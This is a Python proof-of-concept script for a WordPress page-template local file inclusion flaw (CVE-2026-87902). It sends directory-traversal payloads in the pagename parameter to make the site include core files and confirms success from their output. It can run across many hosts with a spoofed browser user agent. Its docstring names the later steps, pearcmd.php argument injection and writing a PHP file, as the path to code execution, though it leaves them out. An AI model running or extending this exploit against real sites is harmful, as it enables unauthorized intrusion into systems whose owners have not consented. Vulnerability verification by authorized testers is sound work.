"""Non-destructive PoC for CVE-2026-87902 (WordPress page-template LFI).

Scope is deliberately limited to the reconnaissance stage that Patchstack
documents as read-only: point the page-template inclusion at an ordinary
WordPress core file that only renders a static document, and observe whether
that file's output comes back. Nothing is written, no PEAR argument injection
is attempted, and no attacker-controlled file is included.

Stage two (pearcmd.php with +config-show) and stage three (writing a PHP file to
disk) are intentionally not implemented: they are the steps that lead to code
execution and are out of scope for proof-of-concept work against live hosts.
"""

from __future__ import annotations

import re
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field

UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)

# Core files that render a static document and are safe to read. wp-links-opml.php
# emits an OPML listing of the site's links; feed-rss2.php emits an RSS document.
SAFE_TARGETS = (
    ("wp-links-opml.php", ("<opml", "<outline", "opml version")),
    ("wp-includes/feed-rss2.php", ("<rss", "<channel", "rss version")),
)

# Traversal depths to try: the theme directory sits several levels below the root.
TRAVERSALS = (
    "templates/../../../../",
    "templates/../../../../../",
    "templates/../../../",
    "templates/../../../../../../",
)

# Markers that mean the request reached a real page rather than the include.
NORMAL_PAGE = ("wp-block", "<body", "site-content", "entry-content")


@dataclass
class PocResult:
    host: str
    page_id: str = ""
    payload: str = ""
    status: int = 0
    length: int = 0
    vulnerable: bool = False
    confidence: float = 0.0
    evidence: str = ""
    baseline_status: int = 0
    baseline_length: int = 0
    matched_markers: list = field(default_factory=list)
    note: str = ""

    def as_dict(self) -> dict:
        return {
            "host": self.host, "page_id": self.page_id, "payload": self.payload,
            "status": self.status, "length": self.length,
            "vulnerable": self.vulnerable, "confidence": self.confidence,
            "baseline_status": self.baseline_status,
            "baseline_length": self.baseline_length,
            "matched_markers": self.matched_markers,
            "evidence": self.evidence[:800], "note": self.note,
        }


def _get(url: str, *, timeout: float = 25.0) -> tuple[int, dict, str]:
    req = urllib.request.Request(url, headers={"User-Agent": UA, "Accept": "*/*"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, {k.lower(): v for k, v in r.headers.items()}, r.read(400_000).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        try:
            body = exc.read(200_000).decode("utf-8", "replace")
        except Exception:  # noqa: BLE001
            body = ""
        return exc.code, {k.lower(): v for k, v in (exc.headers or {}).items()}, body
    except Exception as exc:  # noqa: BLE001
        return -1, {}, str(exc)[:120]


def find_page_id(host: str) -> str:
    """A valid page id is required for the template path to be reached."""
    for path in ("/wp-json/wp/v2/pages?per_page=1", "/?rest_route=/wp/v2/pages&per_page=1"):
        st, _, body = _get("https://" + host + path)
        if st != 200:
            continue
        m = re.search(r'"id"\s*:\s*(\d+)', body)
        if m:
            return m.group(1)
    # Fall back to a low id; most installs have page 2 (Sample Page).
    return "2"


def probe(host: str, *, delay: float = 1.0, page_id: str | None = None) -> PocResult:
    res = PocResult(host=host)
    pid = page_id or find_page_id(host)
    res.page_id = pid
    time.sleep(delay)

    # Baseline: the same page with no traversal, to learn its normal shape.
    base_url = "https://%s/?page_id=%s" % (host, pid)
    st, _, body = _get(base_url)
    res.baseline_status = st
    res.baseline_length = len(body)
    if st == -1:
        res.note = "baseline unreachable"
        return res
    time.sleep(delay)

    for target, markers in SAFE_TARGETS:
        for trav in TRAVERSALS:
            pagename = trav + target
            payload = "/?page_id=%s&pagename=%s" % (pid, urllib.parse.quote(pagename, safe=""))
            url = "https://" + host + payload
            st2, hdrs, body2 = _get(url)
            res.payload = payload
            res.status = st2
            res.length = len(body2)
            if st2 == -1:
                time.sleep(delay)
                continue

            low = body2.lower()
            hits = [m for m in markers if m in low]
            is_normal_page = any(n in low for n in NORMAL_PAGE) and not hits

            if hits and len(body2) > 40:
                res.vulnerable = True
                res.matched_markers = hits
                res.confidence = 0.9 if len(hits) >= 2 else 0.75
                idx = low.find(hits[0])
                res.evidence = body2[max(0, idx - 200): idx + 900]
                res.note = "core file content returned through page-template resolution"
                return res

            if is_normal_page:
                res.note = "normal page rendered; include did not take effect"
            time.sleep(delay)

    if not res.vulnerable and not res.note:
        res.note = "no traversal variant returned core file content"
    return res


def probe_many(hosts: list[str], *, delay: float = 1.0) -> list[PocResult]:
    out: list[PocResult] = []
    for h in hosts:
        try:
            out.append(probe(h, delay=delay))
        except Exception as exc:  # noqa: BLE001
            r = PocResult(host=h)
            r.note = "error: " + str(exc)[:100]
            out.append(r)
        time.sleep(delay * 2)
    return out
